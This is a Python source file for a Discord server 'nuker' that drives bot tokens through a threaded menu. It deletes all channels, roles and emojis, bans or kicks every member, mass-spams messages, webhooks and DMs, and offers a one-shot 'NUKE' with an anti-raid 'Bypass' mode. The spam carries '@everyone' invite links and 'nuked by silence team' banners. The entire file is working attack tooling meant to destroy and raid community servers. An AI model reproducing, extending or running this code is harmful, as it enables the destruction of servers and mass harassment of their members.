

import sys, os

missing_modules = []

with open("requirements.txt", "r") as file:

    lines = [i.strip() for i in file.readlines()]

for line in lines:

    if "==" in line:

        module = line.split("==")[0]

    else:

        module = line

    try:

        __import__(module)

    except ModuleNotFoundError:

        missing_modules.append(module)

else:

    if len(missing_modules) != 0:

        print("There is some missing modules that you don't have!")

        print("The following command will be executed for installing those modules: " , "pip install " + " && ".join(missing_modules))

        i = input("Do you want to install them? [y,n]: ")

        if i.lower().strip().startswith("y"):

            os.system("pip install " + " ".join(missing_modules))

        else:

            print("Goodbye !")

            sys.exit()

import requests as req, time, json

from pystyle import *

from colorama import Fore

from threading import Thread

import asyncio

from random import choice as choisex

from Plugins.logger import Logger

from Plugins.tools import Tools

from Plugins.nuking import Nuking

from Plugins.multi_nuker import MultiNuker

from Plugins.funcs import Funcs

from Plugins.colors import Palette

global_timeot = 0.0004

palette = Palette()

tokens = None

names = None

channel_names = ["「🔝」𝔰𝔦𝔩𝔢𝔫𝔠𝔢 𝔬𝔫 𝔱𝔬𝔭", "「💀」ɴᴜᴋᴇᴅ ʙʏ ꜱɪʟᴇɴᴄᴇ ᴛᴇᴀᴍ ", "「🤣」Sιʅҽɳƈҽ ιʂ Ⴆҽƚƚҽɾ", "「♥️」𝓷𝓾𝓴𝓮𝓭 𝔀𝓲𝓽𝓱 𝓼𝓲𝓵𝓮𝓷𝓬𝓮"]

amount = None

guild_name = None

invite_link = None

info = None

async def main(tokens: list, guild_id):

    token = tokens[0]                               

    headers = {"Authorization": "Bot %s" % token, "Content-Type": 'application/json'}

    System.Clear()

    Funcs.print_logo()

    global info

    if not info:

        info = Tools.information(guild_id, token)

    menu = """
┌────────────────────────────────── [Menu] ────────────────────────────────────┐
│ 01. Delete All Channels    08. Webhook Spam Guild     15. Change Guild Icon  │
│ 02. Delete All Roles       09. Message Spam Guild     16. Remove all emojis  │
│ 03. Ban All Members        10. Rename all channels    17. DM all members     │
│ 04. Kick All Members       11. Rename all roles       18. NUKE               │
│ 05. Create Channels        12. Nick All Users         19. Exit               │
│ 06. Create Roles           13. UnNick All users                              │
│ 07. Unban All Members      14. Change Guild Name                             │
└──────────────────────────────────────────────────────────────────────────────┘

"""

    async def back_to_menu():

        input(f"{palette.red}\nPress Enter to return to the main menu.{palette.fuck}\n")

        return

    nuker = MultiNuker(tokens, guild_id)

    Logger.Log.info(f"Loaded {len(tokens)} bot(s)")

    try:

        with open("session.json", "r") as f:

            config = json.load(f)

            whitelist = [str(i) for i in config.get("whitelist", [])]

    except FileNotFoundError:

        whitelist = []

        Logger.Error.error("session.json not found")

    except json.JSONDecodeError:

        whitelist = []

        Logger.Error.error("session.json invalid - no whitelisted Users")

    while True:

        print(Colorate.Vertical(Colors.DynamicMIX((Col.red, Col.orange)), menu))

        num = lambda n: "0"+n if len(n) != 2 else n

        pu, re, bl, pi, ye, gr = Col.purple, Col.red, Col.blue, Col.pink, Fore.YELLOW, Fore.GREEN

        choice = Funcs.get_input(f"{Col.orange}┌─╼{re}[{palette.grassy_green}${re}] {Col.orange}{info['user']['username']}{palette.red}@{palette.grassy_green}{info['guild']['name']}\n{Col.orange}└────╼{palette.grey} >>{palette.better_purpule} Choose: {Fore.CYAN}", checker=lambda x: x.isnumeric() and int(x) != 0 and int(x) <= 19)

        choice = num(choice)

        print()

        if choice == "01":

            url = Tools.api("guilds/%s/channels" % guild_id)

            request = req.get(url, headers=headers, proxies=Tools.proxy())

            if request.status_code != 200:

                Logger.Error.error("Failed to fetch channels with status code: %s" % request.status_code)

                await back_to_menu()

                continue

            channels = [i["id"] for i in request.json()]

            def deleter(channel_id):

                if nuker.delete_channel(channel_id):

                    Logger.Success.delete(channel_id)

                else:

                    Logger.Error.delete(channel_id)

            Logger.Log.started()

            threads = []

            for channel in channels:

                t = Thread(target=deleter, args=(channel,))

                t.start()

                threads.append(t)

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "02":

            url = Tools.api("guilds/%s/roles" % guild_id)

            request = req.get(url, headers=headers, proxies=Tools.proxy())

            if request.status_code != 200:

                Logger.Error.error("Failed to fetch roles with status code: %s" % request.status_code)

                await back_to_menu()

                continue

            roles = [i["id"] for i in request.json()]

            def delete_role(role):

                status = nuker.delete_role(role)

                if status:

                    Logger.Success.delete(role)

                else:

                    Logger.Error.delete(role)

            Logger.Log.started()

            threads = []

            for role in roles:

                t = Thread(target=delete_role, args=(role, ))

                t.start()

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "03":

            api = Tools.api("/guilds/%s/members" % guild_id)

            users = await Tools.break_limit(api, token)

            users_to_ban = [m for m in users if (m.get('user', m).get('id')) not in whitelist]

            Logger.Log.info(f"{len(users) - len(users_to_ban)} Users whitelisted, {len(users_to_ban)} will be banned")

            async def ban(member_obj):

                member_id = member_obj.get('user', member_obj).get('id')

                username = member_obj.get('user', {}).get('username', member_id)

                if await asyncio.to_thread(nuker.ban, member_id):

                    Logger.Success.success(f"Banned {Fore.YELLOW}{username}")

                else:

                    Logger.Error.error(f"Failed to ban {Fore.RED}{username}")

            Logger.Log.started()

            tasks = [ban(member) for member in users_to_ban]

            await asyncio.gather(*tasks)

            await back_to_menu()

        elif choice == "04":

            api = Tools.api("/guilds/%s/members" % guild_id)

            users = await Tools.break_limit(api, token)

            def kick(member_obj):

                member_id = member_obj.get('user', member_obj).get('id')

                if nuker.kick(member_id):

                    Logger.Success.success("Kicked %s%s" % (Fore.YELLOW, member_id))

                else:

                    Logger.Error.error("Failed to kick %s%s" % (Fore.RED, member_id))

            total = len(users)

            members_per_arrary = round(total/6)

            members_1, members_2, members_3, members_4, members_5, members_6 = [],[],[],[],[],[]

            for member in users:

                if len(members_1) != members_per_arrary:

                    members_1.append(member)

                else:

                    if len(members_2) != members_per_arrary:

                        members_2.append(member)

                    else:

                        if len(members_3) != members_per_arrary:

                            members_3.append(member)

                        else:

                            if len(members_4) != members_per_arrary:

                                members_4.append(member)

                            else:

                                if len(members_5) != members_per_arrary:

                                    members_5.append(member)

                                else:

                                    if len(members_6) != members_per_arrary:

                                        members_6.append(member)

                                    else:

                                        pass

            Logger.Log.started()

            while len(members_1) != 0:

                if len(members_1) != 0:

                    Thread(target=kick, args=(members_1[0], )).start()

                    members_1.pop(0)

                if len(members_2) != 0:

                    Thread(target=kick, args=(members_2[0], )).start()

                    members_2.pop(0)

                if len(members_3) != 0:

                    Thread(target=kick, args=(members_3[0], )).start()

                    members_3.pop(0)

                if len(members_4) != 0:

                    Thread(target=kick, args=(members_4[0], )).start()

                    members_4.pop(0)

                if len(members_5) != 0:

                    Thread(target=kick, args=(members_5[0], )).start()

                    members_5.pop(0)

                if len(members_6) != 0:

                    Thread(target=kick, args=(members_6[0], )).start()

                    members_6.pop(0)

            await back_to_menu()

        elif choice == "05":

            name = Funcs.get_input("Enter a name for channels: ", lambda x: len(x) < 100 and x != "")

            count = Funcs.get_input("How many channels do you want to create? [1,500]: ", lambda x: x.isnumeric() and int(x) != 0 and int(x) <= 500)

            count = int(count)

            channel_type = Funcs.get_input("Enter the type of the channels: [text, voice]: ", lambda x: x.lower().strip() in ["text", "voice"])

            types = {"voice": 2, "text": 0}

            channel_type = types[channel_type]

            def creator(name, channel_type):

                status = nuker.create_channel(name, channel_type)

                if status:

                    Logger.Success.create(status)

                else:

                    Logger.Error.create(name)

            Logger.Log.started()

            threads = []

            for i in range(count):

                t = Thread(target=creator, args=(name, channel_type))

                t.start()

                threads.append(t)

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "06": 

            name = Funcs.get_input("Enter a name for roles: ", lambda x: len(x) < 100 and x != "")

            count = Funcs.get_input("How many roles do you want to create? [1,250]: ", lambda x: x.isnumeric() and int(x) != 0 and int(x) <= 250)

            count = int(count)

            Logger.Log.started()

            def create(name):

                status = nuker.create_role(name)

                if status:

                    Logger.Success.create(status)

                else:

                    Logger.Error.create(name)

            threads = []

            for _ in range(count):

                t = Thread(target=create, args=(name, ))

                t.start()

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "07":

            url = Tools.api(f"/guilds/{guild_id}/bans")

            banned_users = await Tools.break_limit(url, token)

            Logger.Log.started()

            def unban(ban_obj):

                member_id = ban_obj.get('user', ban_obj).get('id')

                if nuker.unban(member_id):

                    Logger.Success.success("Unbanned %s" % member_id)

                else:

                    Logger.Error.error("Failed to unban %s" % member_id)

            threads = []

            for banned in banned_users:

                t = Thread(target=unban, args=(banned, ))

                t.start()

                threads.append(t)

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "08":

            url = Tools.api("/guilds/%s/channels" % guild_id)

            message = Funcs.get_input("Enter a message for spam: ", lambda x: len(x) <= 4000 and x != "")

            count = Funcs.get_input("how many times do you want to send this message? [1, ∞]: ", lambda x: x.isnumeric() and int(x) != 0)

            request = req.get(url, headers=headers, proxies=Tools.proxy())

            if not request.status_code == 200:

                Logger.Error.error("There was an error while fetching channels: %s" % request.status_code)

                await back_to_menu()

                continue

            channels = [i["id"] for i in request.json()]

            chunk_size = round(len(channels) / 2) if len(channels) > 0 else 1

            def mass_webhook(channels):

                def create_webhook(channel):

                    status = nuker.create_webhook(channel)

                    if status:

                        Logger.Success.create(status)

                        Thread(target=nuker.send_webhook, args=(status, message, int(count))).start()

                    else:

                        Logger.Error.error("Failed to create webhook from %s" % channel)

                for channel in channels:

                    Thread(target=create_webhook, args=(channel, )).start()

                    time.sleep(global_timeot)

            channels = Tools.chunker(channels, chunk_size)

            Logger.Log.started()

            threads = []

            for channel_list in channels:

                t = Thread(target=mass_webhook, args=(channel_list, ))

                t.start()

                threads.append(t)

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "09":

            url = Tools.api("/guilds/%s/channels" % guild_id)

            message = Funcs.get_input("Enter a message for spam: ", lambda x: len(x) <= 4000 and x != "")

            count = Funcs.get_input("how many times do you want to send this message? [1, ∞]: ", lambda x: x.isnumeric() and int(x) != 0)

            request = req.get(url, headers=headers, proxies=Tools.proxy())

            if not request.status_code == 200:

                Logger.Error.error("There was an error while fetching channels: %s" % request.status_code)

                await back_to_menu()

                continue

            channels = [i["id"] for i in request.json()]

            def send_message(channel, message):

                if nuker.send_message(channel, message):

                    Logger.Success.success("Sent message in %s%s" % (Fore.BLUE, channel))

                else:

                    Logger.Error.error("Failed to send message in %s" % channel)

            Logger.Log.started()

            threads = []

            for i in range(int(count)):

                for channel in channels:

                    t = Thread(target=send_message, args=(channel, message))

                    t.start()

                    threads.append(t)

                    time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "11":

            name = Funcs.get_input("Enter a name for roles: ", lambda x: len(x) <= 100 and x != "")

            url = Tools.api("guilds/%s/roles" % guild_id)

            request = req.get(url, headers=headers, proxies=Tools.proxy())

            if request.status_code != 200:

                Logger.Error.error("Failed to fetch roles with status code: %s" % request.status_code)

                await back_to_menu()

                continue

            roles = [i["id"] for i in request.json()]

            def rename(role_id, name):

                if nuker.rename_role(role_id, name):

                    Logger.Success.success("Renamed %s" % role_id)

                else:

                    Logger.Error.error("Failed to rename %s" % role_id)

            Logger.Log.started()

            threads = []

            for role in roles:

                t = Thread(target=rename, args=(role, name))

                t.start()

                threads.append(t)

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "12":

            name = Funcs.get_input("Enter a nick name for members: ", lambda x: len(x) <= 100 and x != "")

            api = Tools.api("/guilds/%s/members" % guild_id)

            users = await Tools.break_limit(api, token)

            def change(member_obj, nick):

                member_id = member_obj.get('user', member_obj).get('id')

                if nuker.change_nick(member_id, nick):

                    Logger.Success.success("Changed nickname for %s" % member_id)

                else:

                    Logger.Error.error("Failed to change nickname for %s" % member_id)

            Logger.Log.started()

            threads = []

            for user in users:

                t = Thread(target=change, args=(user, name))

                threads.append(t)

                t.start()

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "13":

            api = Tools.api("/guilds/%s/members" % guild_id)

            users = await Tools.break_limit(api, token)

            def change(member_obj, nick):

                member_id = member_obj.get('user', member_obj).get('id')

                if nuker.change_nick(member_id, nick):

                    Logger.Success.success("Changed nickname for %s" % member_id)

                else:

                    Logger.Error.error("Failed to change nickname for %s" % member_id)

            Logger.Log.started()

            threads = []

            for user in users:

                t = Thread(target=change, args=(user, None))

                threads.append(t)

                t.start()

                time.sleep(global_timeot)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "14":

            name = Funcs.get_input("Enter a nick name for guild: ", lambda x: len(x) <= 100 and x != "")

            Logger.Log.started()

            if nuker.rename_guild(name):

                Logger.Success.success("Changed Guild name to %s" % name)

            else:

                Logger.Error.error("Failed to change name")

            await back_to_menu()

        elif choice == "15":

            Cursor.HideCursor()

            path = Funcs.get_input("Drag and drop the new icon or enter its path(use 'd' for default icon in root folder): ", lambda x: (x == 'd') or (os.path.exists(x) and (x.endswith(".jpg") or x.endswith(".png") )))

            path = path if not path == 'd' else "./server_icon.png"

            Logger.Log.started()

            if nuker.change_guild_icon(path):

                Logger.Success.success("Changed Guild icon")

            else:

                Logger.Error.error("Failed to change icon")

            Cursor.ShowCursor()

            await back_to_menu()

        elif choice == "16":

            url = Tools.api(f"guilds/{guild_id}/emojis")

            request = req.get(url, headers=headers, proxies=Tools.proxy())

            if not request.status_code == 200:

                Logger.Error.error("There was an error while fetching guild emojis")

                await back_to_menu()

                continue

            emojis = [[i["id"], i["name"]] for i in request.json()]

            Logger.Log.started()

            for id, name in emojis:

                if nuker.remove_emoji(id):

                    Logger.Success.delete("%s - %s" % (id, name))

                else:

                    Logger.Error.delete("%s - %s" % (id, name))

            else:

                await back_to_menu()

        elif choice == "17":

            message = Funcs.get_input("Enter a message for send to them direct message: ", lambda x: x != "" and len(x) <= 4000)

            api = Tools.api("/guilds/%s/members" % guild_id)

            users = await Tools.break_limit(api, token)

            send_dm = lambda member_obj, message: Logger.Success.success("Sent DM to %s" % member_obj.get('user', member_obj).get('id')) if nuker.send_direct_message(member_obj.get('user', member_obj).get('id'), message) else Logger.Error.error("Failed to send direct message to %s" % member_obj.get('user', member_obj).get('id'))

            threads = []

            Logger.Log.started()

            for user in users:

                t = Thread(target=send_dm, args=(user, message))

                t.start()

                time.sleep(global_timeot + 0.5)

            else:

                for thread in threads: thread.join()

                await back_to_menu()

        elif choice == "18":

            methods = """
    01. Destroy - deletes all channels, roles, emojis and starts spamming, creating channels and banning members
    02. Bypass - A Method for bypassing Security and AntiRaid Bots
    03. Back

    """

            print(palette.better_purpule)

            print(methods)

            ch = Funcs.get_input(f"{palette.sexy_blue} Choose: {Fore.CYAN}", checker=lambda x: x.isnumeric() and int(x) != 0 and int(x) <= 4)

            ch = num(ch)

            global names, amount, invite_link, guild_name

            if ch == "01":

                invite_link = Funcs.get_input("Enter your invite link: ", lambda x: x != "") if not invite_link else invite_link

                if not names:

                    name = Funcs.get_input("Enter your name: ", lambda x: x != "")

                    names = ["「🤣」ʂìӀҽղçҽ ƒմçҟҽժ վօմ", 

                            "「🤣」千ㄩ匚Ҝ乇ᗪ 乃ㄚ 卄乇几几乇",

                            "「🔝」ꜱɪʟᴇɴᴄᴇ ᴏɴ ᴛᴏᴘ",

                            "「💀」𝔡𝔢𝔰𝔱𝔯𝔬𝔶𝔢𝔡 𝔴𝔦𝔱𝔥 𝔰𝔦𝔩𝔢𝔫𝔠𝔢",

                            "「💀」𝓝𝓾𝓴𝓮𝓭 𝓫𝔂 𝓗𝓮𝓷𝓷𝓮",]

                    names = [i % name for i in names]

                amount = amount if amount else 100

                print(palette.red+"Nuking in 3 seconds..."+palette.fuck)

                time.sleep(3)

                Logger.Log.started()

                s = Logger.Success

                e = Logger.Error

                del_channel = lambda id: s.delete(id) if nuker.delete_channel(id) else e.delete(id)

                del_role = lambda id: s.delete(id) if nuker.delete_role(id) else e.delete(id)

                del_emoji = lambda id: s.delete(id) if nuker.remove_emoji(id) else e.delete(id)

                threads = []

                def purge_server():

                    def delete_emoji(id):

                        del_emoji(id)

                        time.sleep(0.2)

                    try:

                        channels = [i["id"] for i in req.get(Tools.api(f"guilds/{guild_id}/channels"), headers=headers, proxies=Tools.proxy()).json()]

                    except: channels = []

                    try:

                        roles = [i["id"] for i in req.get(Tools.api(f"guilds/{guild_id}/roles"), headers=headers, proxies=Tools.proxy()).json()]

                    except: roles = []

                    try:

                        emojis = [i["id"] for i in req.get(Tools.api(f"guilds/{guild_id}/emojis"), headers=headers, proxies=Tools.proxy()).json()]

                    except: emojis = []

                    for channel in channels:

                        t = Thread(target=del_channel, args=[channel])

                        t.start()

                        threads.append(t)

                    for role in roles:

                        t = Thread(target=del_role, args=[role])

                        t.start()

                        threads.append(t)

                    for emoji in emojis:

                        t = Thread(target=delete_emoji, args=[emoji])

                        t.start()

                        threads.append(t)

                async def ban_members(users):

                    total = len(users)

                    members_per_arrary = round(total/6)

                    members_1, members_2, members_3, members_4, members_5, members_6 = [],[],[],[],[],[]

                    for member in users:

                        if len(members_1) != members_per_arrary:

                            members_1.append(member)

                        else:

                            if len(members_2) != members_per_arrary:

                                members_2.append(member)

                            else:

                                if len(members_3) != members_per_arrary:

                                    members_3.append(member)

                                else:

                                    if len(members_4) != members_per_arrary:

                                        members_4.append(member)

                                    else:

                                        if len(members_5) != members_per_arrary:

                                            members_5.append(member)

                                        else:

                                            if len(members_6) != members_per_arrary:

                                                members_6.append(member)

                                            else:

                                                pass

                    def ban(member_obj):

                        member_id = member_obj.get('user', member_obj).get('id') if isinstance(member_obj, dict) else member_obj

                        if nuker.ban(member_id):

                            Logger.Success.success("Banned %s %s" % (Fore.YELLOW, member_id))

                        else:

                            Logger.Error.error("Failed to ban %s %s" % (Fore.RED, member_id))

                    Logger.Log.started()

                    while len(members_1) != 0:

                        if len(members_1) != 0:

                            Thread(target=ban, args=(members_1[0], )).start()

                            members_1.pop(0)

                        if len(members_2) != 0:

                            Thread(target=ban, args=(members_2[0], )).start()

                            members_2.pop(0)

                        if len(members_3) != 0:

                            Thread(target=ban, args=(members_3[0], )).start()

                            members_3.pop(0)

                        if len(members_4) != 0:

                            Thread(target=ban, args=(members_4[0], )).start()

                            members_4.pop(0)

                        if len(members_5) != 0:

                            Thread(target=ban, args=(members_5[0], )).start()

                            members_5.pop(0)

                        if len(members_6) != 0:

                            Thread(target=ban, args=(members_6[0], )).start()

                            members_6.pop(0)

                def create(amount: int):

                    choice_func = choisex

                    def create_role():

                        name = choice_func(names)

                        status = nuker.create_role(name)

                        if status: s.create(status)

                        else: e.create(name)

                    def create_channel(name):

                        name = choice_func(channel_names)

                        status = nuker.create_channel(name, 0)

                        if status: 

                            s.create(status)

                            webhook = nuker.create_webhook(status)

                            if webhook:

                                Thread(target=nuker.send_webhook, args=(webhook, f"# {choisex(names)} @everyone {invite_link}", amount)).start()

                            for i in range(amount):

                                nuker.send_message(status, f"# {choisex(names)} @everyone {invite_link}")

                        else: e.create(name)

                    for i in range(amount):

                        t = Thread(target=create_role)

                        t.start()

                        t2 = Thread(target=create_channel, args=(choice_func(names), ))

                        t2.start()        

                        threads.append(t)

                        threads.append(t2)

                nuker.change_guild_icon("./server_icon.png")

                nuker.rename_guild(choisex(names) if not guild_name else guild_name)

                Thread(target=purge_server ).start()

                Thread(target=create, args = (100,)).start()

                Logger.Log.info("Fetching members for banning...")

                users = await Tools.break_limit(Tools.api(f"/guilds/{guild_id}/members"), token)

                user_ids = [m.get('user', m).get('id') for m in users]

                users_to_ban = [m for m in user_ids if m not in whitelist]

                await ban_members(users_to_ban)

                Logger.Success.success(f"{Fore.GREEN}Nuked!{Fore.RESET}")

                sys.exit(0)

            elif ch == "02":

                invite_link = Funcs.get_input("Enter your invite link: ", lambda x: x != "") if not invite_link else invite_link

                amount = round(amount / 2) if amount else 50

                def bypass():

                    if nuker.sussy_create_channel():

                        Logger.Success.create("Created 2 channels with bypassing")

                    else:

                        Logger.Error.create("Failed to bypass")

                threads = []

                for i in range(amount):

                    t = Thread(target=bypass, )

                    t.start()

                    threads.append(t)

                else:

                    for thread in threads: thread.join()

                    try:

                        channels = [i["id"] for i in req.get(Tools.api(f"guilds/{guild_id}/channels"), headers=headers, proxies=Tools.proxy()).json()]

                    except: channels = []

                    for i in range(amount):

                        for channel in channels:

                            Thread(target=nuker.send_message, args=(channel, f"# {choisex(names)} @everyone {invite_link}" )).start()

                    Logger.Success.success(f"{Fore.GREEN}Bypass nuke completed!{Fore.RESET}")

                    sys.exit(0)

            elif ch == "03":

                await back_to_menu()

                continue

        elif choice == "19":

            print(f"{palette.red}Goodbye!{palette.fuck}")

            sys.exit()

def start(args):

    global tokens, names, amount, invite_link, guild_name

    if len(args) != 1:

        if args[1].endswith(".json") and os.path.exists(args[1]):

            with open(args[1], "r", encoding="utf8") as fp:

                j = json.loads(fp.read())

            raw_token = j.get("Token")

            if isinstance(raw_token, list):

                tokens = raw_token

            elif raw_token:

                tokens = [raw_token]

            names = j.get("SpamTexts")

            amount = j.get("SpamAmount")

            guild_name = j.get("ServerName")

            invite_link = j.get("SpamInviteLink")

    System.Clear()

    System.Size(160, 40)

    if not tokens:

        single = Funcs.get_input("Please Enter your token: ", lambda x: x != "" and not x.isnumeric() and Tools.check_token(x))

        tokens = [single]

    else:

        valid = []

        for t in tokens:

            if Tools.check_token(t):

                valid.append(t)

            else:

                Logger.Error.error(f"Invalid token skipped: {t[:10]}...")

        if not valid:

            single = Funcs.get_input("No valid tokens found. Please Enter a token: ", lambda x: x != "" and not x.isnumeric() and Tools.check_token(x))

            tokens = [single]

        else:

            tokens = valid

    print(f"\n{palette.better_purpule}Fetching guilds for {len(tokens)} bots...{Fore.RESET}")

    bot_info = []

    for t in tokens:

        g = Tools.get_guilds(t)

        if g is None: g = []

        try:

            bot_user = req.get("https://discord.com/api/v10/users/@me", headers={"Authorization": "Bot %s" % t}, proxies=Tools.proxy()).json()

            bot_name = bot_user.get("username", "Unknown Bot")

        except:

            bot_name = "Unknown Bot"

        bot_info.append({"token": t, "name": bot_name, "guilds": g})

    if not any(b["guilds"] for b in bot_info):

        Logger.Error.error("No guilds found across any bots.")

        sys.exit()

    num = 1

    _guildmap = {}                                                 

    print()

    if len(tokens) > 1:

        guild_sets = [set([g[0] for g in b["guilds"]]) for b in bot_info if b["guilds"]]

        if len(guild_sets) == len(bot_info) and len(bot_info) > 0:

            shared_guild_ids = set.intersection(*guild_sets)

        else:

            shared_guild_ids = set()

        if shared_guild_ids:

            print(f"{palette.sexy_blue}══════════ Shared Servers (all Bots) ══════════{Fore.RESET}")

            for guild_id in shared_guild_ids:

                current_name = next(g[1] for b in bot_info for g in b["guilds"] if g[0] == guild_id)

                print(f"  {palette.sky_blue}{num}{palette.sexy_blue} - {palette.magenta}{guild_id}{palette.sky_blue}  {current_name}")

                _guildmap[str(num)] = {"guild_id": guild_id, "tokens": tokens}

                num += 1

            print()

    else:

        shared_guild_ids = set()

    for b in bot_info:

        unique_guilds = [g for g in b["guilds"] if g[0] not in shared_guild_ids]

        if unique_guilds:

            print(f"{palette.sexy_blue}══════════ Bot: {palette.better_purpule}{b['name']}{palette.sexy_blue} ══════════{Fore.RESET}")

            for g in unique_guilds:

                guild_id = g[0]

                current_name = g[1]

                print(f"  {palette.sky_blue}{num}{palette.sexy_blue} - {palette.magenta}{guild_id}{palette.sky_blue}  {current_name}")

                _guildmap[str(num)] = {"guild_id": guild_id, "tokens": [b["token"]]}

                num += 1

            print()

    guild_choice = Funcs.get_input("Please Enter the guild id or its number: ", lambda x: x != "" and (x in _guildmap or any(x == v["guild_id"] for v in _guildmap.values())))

    if guild_choice in _guildmap:

        selected_guild = _guildmap[guild_choice]["guild_id"]

        selected_tokens = _guildmap[guild_choice]["tokens"]

    else:

        selected_guild = guild_choice

        selected_tokens = next(v["tokens"] for v in _guildmap.values() if v["guild_id"] == guild_choice)

    asyncio.run(main(selected_tokens, selected_guild))

if __name__ == "__main__":

    args = sys.argv

    try:

        start(args)

    except KeyboardInterrupt:

        print(f"\n{Fore.RED}Goodbye!{Fore.RESET}")

        sys.exit(0)

